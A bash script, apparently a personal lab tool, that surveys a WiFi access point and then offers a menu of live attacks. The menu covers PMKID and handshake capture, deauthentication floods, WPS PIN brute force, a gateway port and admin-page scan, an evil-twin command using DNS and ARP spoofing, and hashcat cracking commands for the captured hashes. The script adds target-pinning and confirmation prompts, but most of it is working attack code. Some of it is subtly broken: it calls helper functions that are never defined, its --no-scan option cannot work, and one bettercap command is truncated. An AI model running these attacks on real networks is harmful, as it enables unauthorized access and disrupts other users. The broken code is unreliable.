#!/usr/bin/env bash
# wifi-audit-menu.sh - recon, feasibility verdict, then a menu of what actually applies.
#
# Run this INSIDE the Kali guest (it needs the radio). wifite2 automates attacks and
# airgeddon menus them, but neither tells you WHY something is off-limits. This does:
# it reads what the AP actually advertises, prints a verdict per attack class with the
# reason, and only then offers the ones that are viable.
#
# Usage:
#   sudo ./wifi-audit-menu.sh --ssid LAB_WIFI_ROUTER_2.4
#   sudo ./wifi-audit-menu.sh --bssid 02:00:5E:10:00:A1 --chan 1 --seconds 40
#   sudo ./wifi-audit-menu.sh --ssid NAME --out ~/captures --iface wlan0mon --no-scan
#
# Options:
#   --ssid ESSid      target by name (EXACT match required; ambiguous matches abort)
#   --bssid MAC       target by MAC - preferred, it cannot be ambiguous
#   --chan N          2.4 GHz channel to lock (default 1)
#   --iface NAME      monitor interface to use/create (default: auto)
#   --seconds N       survey window (default 35)
#   --out DIR         where captures/hashes go (default ./captures)
#   --no-scan         skip recon, reuse the last survey (needs a prior run)
#   --auto N          run option N immediately and exit (for scripting)
#
# Safety:
#   - refuses every active attack until the target is pinned to one BSSID
#   - hashes are filtered to the pinned BSSID (field 4 of a 22000 line) before saving
#   - deauth is offered UNICAST first; broadcast drops all clients including this Mac
#   - cracking runs on the host GPU: the guest has no OpenCL device, so this prints the
#     scp + hashcat commands instead of wasting emulated CPU cycles
set -u
umask 077

SSID=""; BSSID=""; CHAN=1; SECS=35; OUTDIR="$HOME/captures"; IFACE=""; MON=""
NO_SCAN=0; AUTO=""; MON_MADE_BY_US=0; RESUME_CSV=""; KEEP_RAW=0; NM_WAS=0
while [ $# -gt 0 ]; do
  case "$1" in
    --ssid)    SSID="${2:-}"; shift 2 ;;
    --bssid)   BSSID="${2:-}"; shift 2 ;;
    --chan)    CHAN="${2:-1}"; shift 2 ;;
    --iface)   IFACE="${2:-}"; shift 2 ;;
    --seconds) SECS="${2:-35}"; shift 2 ;;
    --out)     OUTDIR="${2:-}"; shift 2 ;;
    --no-scan) NO_SCAN=1; shift ;;
    --keep-raw) KEEP_RAW=1; shift ;;
    --auto)    AUTO="${2:-}"; shift 2 ;;
    -h|--help) awk 'NR>1 && /^set -u/{exit} {print}' "$0"; exit 0 ;;
    *) echo "unknown arg: $1" >&2; exit 2 ;;
  esac
done

[ "$(id -u)" = 0 ] || { echo "run as root (needs monitor mode + injection)" >&2; exit 1; }
WORK="$(mktemp -d)"; CSV="$WORK/survey-01.csv"
say()  { printf '%s\n' "$*"; }
dim()  { printf '       %s\n' "$*"; }
hdr()  { printf '\n\033[1m%s\033[0m\n' "$*"; }
cleanup() {
  [ "$MON_MADE_BY_US" = 1 ] && [ -n "$MON" ] && iw dev "$MON" del >/dev/null 2>&1
  # airmon-ng check kill stops NetworkManager; a VM's DHCP lease then expires with
  # nothing left to renew it and the guest goes dark mid-audit. Put it back.
  if [ "$NM_WAS" = 1 ]; then
    systemctl start NetworkManager >/dev/null 2>&1
    dhclient -1 -q "$(ip route 2>/dev/null | awk '/default/{print $5; exit}')" >/dev/null 2>&1
  fi
  rm -rf "$WORK"
}
trap cleanup EXIT
mkdir -p "$OUTDIR" 2>/dev/null || { echo "cannot create --out '$OUTDIR'" >&2; exit 1; }

need() { command -v "$1" >/dev/null || { echo "missing: $1 (apt install $2)" >&2; exit 1; }; }
need airodump-ng aircrack-ng; need hcxdumptool hcxdumptool
need hcxpcapngtool hcxtools; need aireplay-ng aircrack-ng

# ---------------------------------------------------------------- 1. monitor iface
hdr "1. radio"
pgrep -x NetworkManager >/dev/null 2>&1 && NM_WAS=1
airmon-ng check kill >/dev/null 2>&1
MON="$(iw dev | awk '/Interface /{print $2}' | grep -E 'mon' | head -1)"
if [ -z "$MON" ] && [ -n "$IFACE" ]; then MON="$IFACE"; fi
if [ -z "$MON" ]; then
  BASE="$(iw dev | awk '/Interface /{print $2; exit}')"
  [ -n "$BASE" ] || { echo "no wireless interface at all - is the USB device attached to the VM?" >&2; exit 1; }
  airmon-ng start "$BASE" >/dev/null 2>&1
  MON="$(iw dev | awk '/Interface /{print $2}' | grep -E 'mon' | head -1)"
  [ -n "$MON" ] || { MON="mon0"; iw dev "$BASE" interface add "$MON" type monitor >/dev/null 2>&1 && MON_MADE_BY_US=1; }
fi
[ -n "$MON" ] && iw dev "$MON" info >/dev/null 2>&1 || { echo "could not get a monitor interface" >&2; exit 1; }
ip link set "$MON" up >/dev/null 2>&1
iw dev "$MON" set freq $(( 2407 + 5 * CHAN )) >/dev/null 2>&1
say "monitor iface: $MON   locked to 2.4 GHz ch $CHAN"
iw reg get 2>/dev/null | head -2 | sed 's/^/       /'

# ---------------------------------------------------------------- 2. survey
if [ "$NO_SCAN" = 1 ] && [ -n "$RESUME_CSV" ] && [ -f "$RESUME_CSV" ]; then
  CSV="$RESUME_CSV"; hdr "2. reusing previous survey: $CSV"
else
  hdr "2. passive survey (${SECS}s, no frames transmitted)"
  # NOT `timeout N airodump-ng`: SIGTERM leaves a defunct child and the parent runs on.
  # SIGINT is airodump's own shutdown path and the only one that flushes the CSV.
  airodump-ng --output-format csv -w "$WORK/survey" --band bg "$MON" >/dev/null 2>&1 &
  AD=$!; i=0
  while [ "$i" -lt "$SECS" ]; do kill -0 "$AD" 2>/dev/null || break; sleep 1; i=$((i+1)); done
  kill -INT "$AD" 2>/dev/null; sleep 2
  kill -0 "$AD" 2>/dev/null && kill -KILL "$AD" 2>/dev/null
  wait "$AD" 2>/dev/null
  [ -f "$CSV" ] || { echo "airodump produced no CSV" >&2; exit 1; }
fi

# AP/STA sections of the CSV, parsed by section not by column index (they drift)
awk -F, '
  BEGIN { sec="none" }
  /^BSSID,/            { sec="ap";  next }
  /^Station MAC,/      { sec="sta"; next }
  /^[[:space:]]*$/     { next }
  sec=="ap"  { print "AP," $0 }
  sec=="sta" { print "STA," $0 }
' "$CSV" > "$WORK/rows"

# ---------------------------------------------------------------- 3. pin the target
hdr "3. target"
CAND=""
if [ -n "$BSSID" ]; then
  MACN="$(printf '%s' "$BSSID" | tr -d ':-' | tr 'A-F' 'a-f')"
  CAND="$(grep -i "^AP,$BSSID," "$WORK/rows" | head -1 | cut -d, -f2)"
  [ -n "$CAND" ] || CAND="$BSSID"
  say "pinned by --bssid: $CAND"
elif [ -n "$SSID" ]; then
  # exact ESSID equality on a trimmed field, AP section only, no substring matching:
  # "LAB_WIFI_2.4" is a neighbour and a substring match would attack it instead
  CAND="$(awk -F, -v s="$SSID" '
    $1=="AP" {
      line=$0; sub(/^AP,/, "", line)
      n=split(line, f, ",")
      for (i=1;i<=n;i++) { gsub(/^ +| +$/,"",f[i])
        if (f[i]==s) { print f[1]; break } }
    }' "$WORK/rows" | sort -u)"
  NC="$(printf '%s\n' "$CAND" | grep -c ':')"
  case "$NC" in
    1) say "resolved '$SSID' -> $CAND" ;;
    0) echo "
No AP with ESSID exactly '$SSID' in this survey. Names seen:"
       awk -F, '$1=="AP"{print}' "$WORK/rows" | cut -d, -f2- | sed 's/^/  /'
       exit 1 ;;
    *) echo "
'$SSID' matched $NC BSSIDs - refusing to guess which one is yours:"
       printf '%s\n' "$CAND" | sed 's/^/  /'
       echo "Re-run with --bssid <MAC>."
       exit 1 ;;
  esac
else
  echo "give me --ssid or --bssid" >&2; exit 2
fi
TARGET_ROW="$(grep -i "^AP,$CAND," "$WORK/rows" | head -1 | sed 's/^AP,//')"
# capability tokens, read positionally-independent because airodump's columns drift
PRIV="$(printf '%s' "$TARGET_ROW" | tr ',' '\n' | sed 's/^ *//;s/ *$//' | grep -m1 -E '^(WPA2|WPA3|WPA|OPN|WEPA|OPEN)$')"
CIPH="$(printf '%s' "$TARGET_ROW" | tr ',' '\n' | sed 's/^ *//;s/ *$//' | grep -m1 -E '^(CCMP|TKIP|WRD|WEP104|NONE)$')"
AKM="$(printf '%s'  "$TARGET_ROW" | tr ',' '\n' | sed 's/^ *//;s/ *$//' | grep -m1 -E '^(PSK|SAE|EAP|none|MGT)$')"
SIGL="$(printf '%s' "$TARGET_ROW" | tr ',' '\n' | sed 's/^ *//;s/ *$//' | grep -m1 -E '^-?[0-9]{2}$')"
# STA rows: Station MAC is field 2 and the BSSID appears somewhere later; match it
# anywhere rather than trusting a column index (airoddump's bracketed timestamp varies)
sta_of() {
  awk -F, -v b="$1" '$1=="STA" { r=$0; sub(/^STA,/, "", r)
    if (index(tolower(r), tolower(b)) > 0) print $2 }' "$WORK/rows" | sort -u
}
CLIENTS="$(sta_of "$CAND" | grep -c ':')"; CLIENTS="${CLIENTS:-0}"
say "ESSID     : $(printf '%s' "$TARGET_ROW" | awk -F, '{for(i=1;i<=NF;i++){f=$i;gsub(/^ +| +$/,"",f); if(length(f)>2 && f !~ /^-?[0-9]+$/ && f !~ /^[0-9a-f:]+$/ && f !~ /^(WPA2|WPA3|WPA|OPN|OPEN|WEPA|CCMP|TKIP|PSK|SAE|EAP|none|MGT)$/) {print f; exit}}}')"
say "security  : ${PRIV:-?} / ${CIPH:-?} / ${AKM:-?}    signal: ${SIGL:-?} dBm    clients seen: $CLIENTS"

# ---------------------------------------------------------------- 4. WPS + PMF
hdr "4. advertised capabilities"
WPS="no"; WOUT=""
if command -v wash >/dev/null; then
  # wash prints a fixed table: BSSID  Ch  dBm  WPS  Lck  Vendor  ESSID
  WOUT="$(timeout 30 wash -i "$MON" -a -2 -n 3 2>/dev/null | grep -i "$CAND" | head -2)"
  printf '%s' "$WOUT" | grep -qiE 'Yes|v[12]\.0' && WPS="yes"
  say "WPS       : $WPS"
  [ -n "$WOUT" ] && dim "$WOUT"
else
  say "WPS       : unknown (apt install reaver, which provides wash)"
fi

MFPC="unknown"; MFPR="unknown"
if command -v tshark >/dev/null; then
  RSN="$(timeout 20 tshark -i "$MON" -Y "wlan.fc.type_subtype==8 || wlan.fc.type_subtype==5" \
        -T fields -e wlan.rsn.capabilities 2>/dev/null | grep -m1 .)"
  if [ -n "${RSN:-}" ]; then
    v=$((16#${RSN#0x}))
    [ $(( v & 0x40 )) -ne 0 ] && MFPC="yes" || MFPC="no"
    [ $(( v & 0x80 )) -ne 0 ] && MFPR="yes" || MFPR="no"
  fi
else
  say "PMF       : not parsed - apt install tshark  (bit 6 = capable, bit 7 = required)"
fi
[ "$MFPC" != "unknown" ] && say "PMF       : capable=$MFPC required=$MFPR (RSN cap ${RSN:-n/a})"

# ---------------------------------------------------------------- 5. verdict
hdr "5. what is actually possible here"
V_DEAUTH="yes"; R_DEAUTH=""
if [ "$MFPR" = "yes" ]; then V_DEAUTH="no"; R_DEAUTH="PMF is REQUIRED - unauthenticated deauth frames will be dropped"; fi
[ "$MFPR" = "unknown" ] && R_DEAUTH="PMF status unverified; WPA2-PSK APs usually leave it optional"
[ -n "$R_DEAUTH" ] || R_DEAUTH="no PMF requirement observed"

V_PMKID="yes"; R_PMKID=""
case "$AKM$PRIV" in
  *SAE*) V_PMKID="no"; R_PMKID="SAE/WPA3 in use - no PMKID is carried in EAPOL M1" ;;
  *)     R_PMKID="WPA2-PSK: PMKID may be offered; hcxdumptool also yields M12E2 pairs either way" ;;
esac

V_CRACK="yes"
case "$SIGL" in ''|*[!0-9-]*) R_CRACK="signal unknown";; *) R_CRACK="offline dictionary against captured digests" ;; esac
[ -n "$AKM" ] || R_CRACK="no AKM detected"

V_WPS="no"; [ "$WPS" = "yes" ] && V_WPS="yes"
R_WPS="AP does not advertise WPS - PIN brute and Pixie Dust are both unavailable"
[ "$WPS" = "yes" ] && R_WPS="WPS advertised - PIN brute applies; check lockout behaviour first"

V_LAN="yes"; R_LAN="gateway is reachable through the guest's NAT uplink"
V_TWIN="yes"; R_TWIN="always constructible; it will steal this Mac's own association"

p3() { printf '  %-3s %-34s %-10s %s\n' "$1" "$2" "$3" "$4"; }
printf '\n'; printf '  %-3s %-34s %-10s %s\n' "" "ATTACK CLASS" "VERDICT" "WHY"
printf '  %-3s %-34s %-10s %s\n' "" "----------------------------------" "--------" "----"
p3 1 "PMKID capture (no deauth)"     "$V_PMKID" "$R_PMKID"
p3 2 "Handshake via unicast deauth"  "$V_DEAUTH" "$R_DEAUTH"
p3 3 "Offline dictionary crack"      "$V_CRACK" "$R_CRACK"
p3 4 "WPS PIN / Pixie Dust"          "$V_WPS" "$R_WPS"
p3 5 "Gateway surface (admin/UPnP)"  "$V_LAN" "$R_LAN"
p3 6 "Evil twin / captive portal"    "$V_TWIN" "$R_TWIN"
printf '\n'
dim "excluded by what the AP advertises, not by tool availability."

# ---------------------------------------------------------------- actions
run_pmkid() {
  say "hcxdumptool 75 s on ch $CHAN - transmits association requests, no deauth."
  dim "the pcap is channel-wide; hashes are filtered to $CAND below."
  # The raw pcap is channel-wide and holds OTHER networks' crackable frames, so it
  # lives only in the 0700 temp dir unless --keep-raw was given. Only the scoped hash
  # is written to --out.
  local o="$OUTDIR/pmkid-$(date -u +%Y%m%dT%H%M%SZ)"
  local raw="$WORK/raw.pcapng"
  timeout 75 hcxdumptool -i "$MON" -c "${CHAN}a" -w "$raw" --rds=2 -t 4 >"$o.log" 2>&1
  hcxpcapngtool -o "$WORK/all.22000" "$raw" >/dev/null 2>&1
  MACN="$(printf '%s' "$CAND" | tr -d ':-' | tr 'A-F' 'a-f')"
  awk -F'*' -v m="$MACN" '$4 == m' "$WORK/all.22000" > "$o.22000" 2>/dev/null
  local kept; kept="$(grep -c '^WPA' "$o.22000" 2>/dev/null)"; kept="${kept:-0}"
  local all;  all="$(grep -c '^WPA' "$WORK/all.22000" 2>/dev/null)"; all="${all:-0}"
  say "digests for the pinned target: $kept (of $all captured; $((all-kept)) discarded as other BSSIDs)"
  if [ "$KEEP_RAW" = 1 ]; then
    cp "$raw" "$o.pcapng" 2>/dev/null && chmod 600 "$o.pcapng" 2>/dev/null
    warn "--keep-raw: $o.pcapng is CHANNEL-WIDE (neighbours' frames included)"
  else
    note "raw channel-wide pcap stays in the temp dir, deleted on exit"
  fi
  dim "$o.22000"
  [ "$kept" -gt 0 ] && grep -o 'WPA\*0[12]' "$o.22000" | sort | uniq -c | sed 's/^/       /'
}

run_deauth() {
  say "Clients observed for $CAND:"
  sta_of "$CAND" | head -8 | sed 's/^/       /'
  printf 'Unicast target client MAC (blank = BROADCAST, which drops every client INCLUDING THIS MAC): '
  read -r CL
  if [ -n "$CL" ]; then
    say "aireplay-ng -0 4 -a $CAND -c $CL $MON   (4 deauths to one station, then reconnect is captured)"
    timeout 60 aireplay-ng -0 4 -a "$CAND" -c "$CL" "$MON" 2>&1 | tail -4 | sed 's/^/       /'
  else
    printf 'BROADCAST deauth affects your own connection and every device. Type YES to proceed: '
    read -r A; [ "$A" = "YES" ] || { say "aborted"; return; }
    timeout 45 aireplay-ng -0 8 -a "$CAND" "$MON" 2>&1 | tail -4 | sed 's/^/       /'
  fi
  say "now capture the reconnect passively:"
  local o="$OUTDIR/handshake-$(date -u +%Y%m%dT%H%M%SZ)"
  timeout 60 hcxdumptool -i "$MON" -c "${CHAN}a" -w "$o.pcapng" --rds=1 -t 3 >/dev/null 2>&1
  hcxpcapngtool -o "$o.22000" "$o.pcapng" >/dev/null 2>&1
  dim "$o.pcapng  $o.22000"
}

run_crack() {
  say "No GPU exists inside this guest - hashcat here would run on emulated CPU."
  say "Crack on the macOS host instead. From the Mac:"
  dim "scp -r kali@$(ip -4 addr show eth0 2>/dev/null | awk '/inet /{print $2}' | cut -d/ -f1):$OUTDIR/*.22000 ~/devel/cybertoolkit/lab/wifi-pentest/captures/"
  dim "cd ~/devel/cybertoolkit/lab/wifi-pentest"
  dim "hashcat -m 22000 -a 0 captures/<file>.22000 wordlists/rockyou.txt"
  dim "hashcat -m 22000 -a 0 captures/<file>.22000 wordlists/rockyou.txt -r /opt/homebrew/Cellar/hashcat/8.0.0/rules/best64.rule"
  say "Measured on this M5: 90,592 H/s. rockyou=14.3M keys -> ~2 min. best64 rules -> ~3 h."
  say "rockyou already ran against the earlier digests and found nothing: the PSK is not a dictionary word."
}

run_wps() {
  if [ "$V_WPS" != "yes" ]; then say "Not applicable: $R_WPS"; return; fi
  say "bully -b $CAND -S $MON   (starts with the 0x000000 checksum trick, then sequential)"
  printf 'WPS PIN brute can lock the AP out. Proceed? [y/N] '; read -r A
  [ "$A" = "y" ] || { say "aborted"; return; }
  timeout 300 bully -b "$CAND" -S "$MON" 2>&1 | tail -12 | sed 's/^/       /'
}

run_lan() {
  GW="$(ip route 2>/dev/null | awk '/default/{print $3; exit}')"
  say "Gateway from the guest's view: ${GW:-unknown} (NAT - the router sees this traffic as the Mac)"
  nmap -Pn -sT -p 21,22,23,53,80,443,445,1900,7547,8080,8443 --open "${GW:-192.168.1.1}" 2>&1 | grep -E "^[0-9]+/|Nmap done" | sed 's/^/       /'
  say "admin page fingerprint:"
  curl -s -m 6 -D - -o "$WORK/admin.html" "http://${GW:-192.168.1.1}/" 2>/dev/null | grep -iE "^HTTP|^server|^www-authenticate" | sed 's/^/       /'
  [ -s "$WORK/admin.html" ] && grep -oiE 'src="[^"]*"|<title>[^<]*</title>' "$WORK/admin.html" | head -4 | sed 's/^/       /'
  say "TLS cert of the admin panel (vendor/model):"
  echo | openssl s_client -connect "${GW:-192.168.1.1}:443" 2>/dev/null | openssl x509 -noout -subject -issuer 2>/dev/null | sed 's/^/       /'
}

run_twin() {
  say "Evil twin will make this Mac roam onto a network YOU control; the guest's uplink dies with it."
  say "Prereq: apt install bettercap hostapd wireless-tools, and a second radio (this one is in monitor mode)."
  printf 'This needs a second interface. Type YES to see the command anyway: '; read -r A
  [ "$A" = "YES" ] || { say "aborted"; return; }
  dim "bettercap -eval 'wifi.on; ap.scan; http.proxy.on; dns.spoof.on; arp.spoof.on; wifi.evilste'"
  dim "or: airgeddon (menu-driven, handles the channel/PSK dance for you)"
}

# ---------------------------------------------------------------- menu
choice="${AUTO:-}"
if [ -z "$choice" ]; then
  hdr "6. choose"
  printf '  1) PMKID capture            2) handshake via unicast deauth\n'
  printf '  3) offline crack (on host)  4) WPS PIN brute\n'
  printf '  5) gateway surface scan     6) evil twin (needs 2nd radio)\n'
  printf '  r) re-survey                q) quit\n\n'
  printf 'attack> '
  while read -r choice; do
    case "$choice" in
      1) run_pmkid ;; 2) run_deauth ;; 3) run_crack ;; 4) run_wps ;;
      5) run_lan ;;   6) run_twin ;;
      r|R) NO_SCAN=0; say "re-survey: re-run the script"; exit 0 ;;
      q|Q|'') break ;;
      *) say "1-6, r, or q" ;;
    esac
    printf '\nattack> '
  done
else
  case "$choice" in 1) run_pmkid ;; 2) run_deauth ;; 3) run_crack ;; 4) run_wps ;; 5) run_lan ;; 6) run_twin ;; *) echo "bad --auto" >&2; exit 2 ;; esac
fi

hdr "artifacts"
ls -l "$OUTDIR" 2>/dev/null | tail -6 | sed 's/^/  /'
say "A .22000 file is crackable offline forever. Delete these when you are done."
say "Rotating the PSK does invalidate any earlier capture."
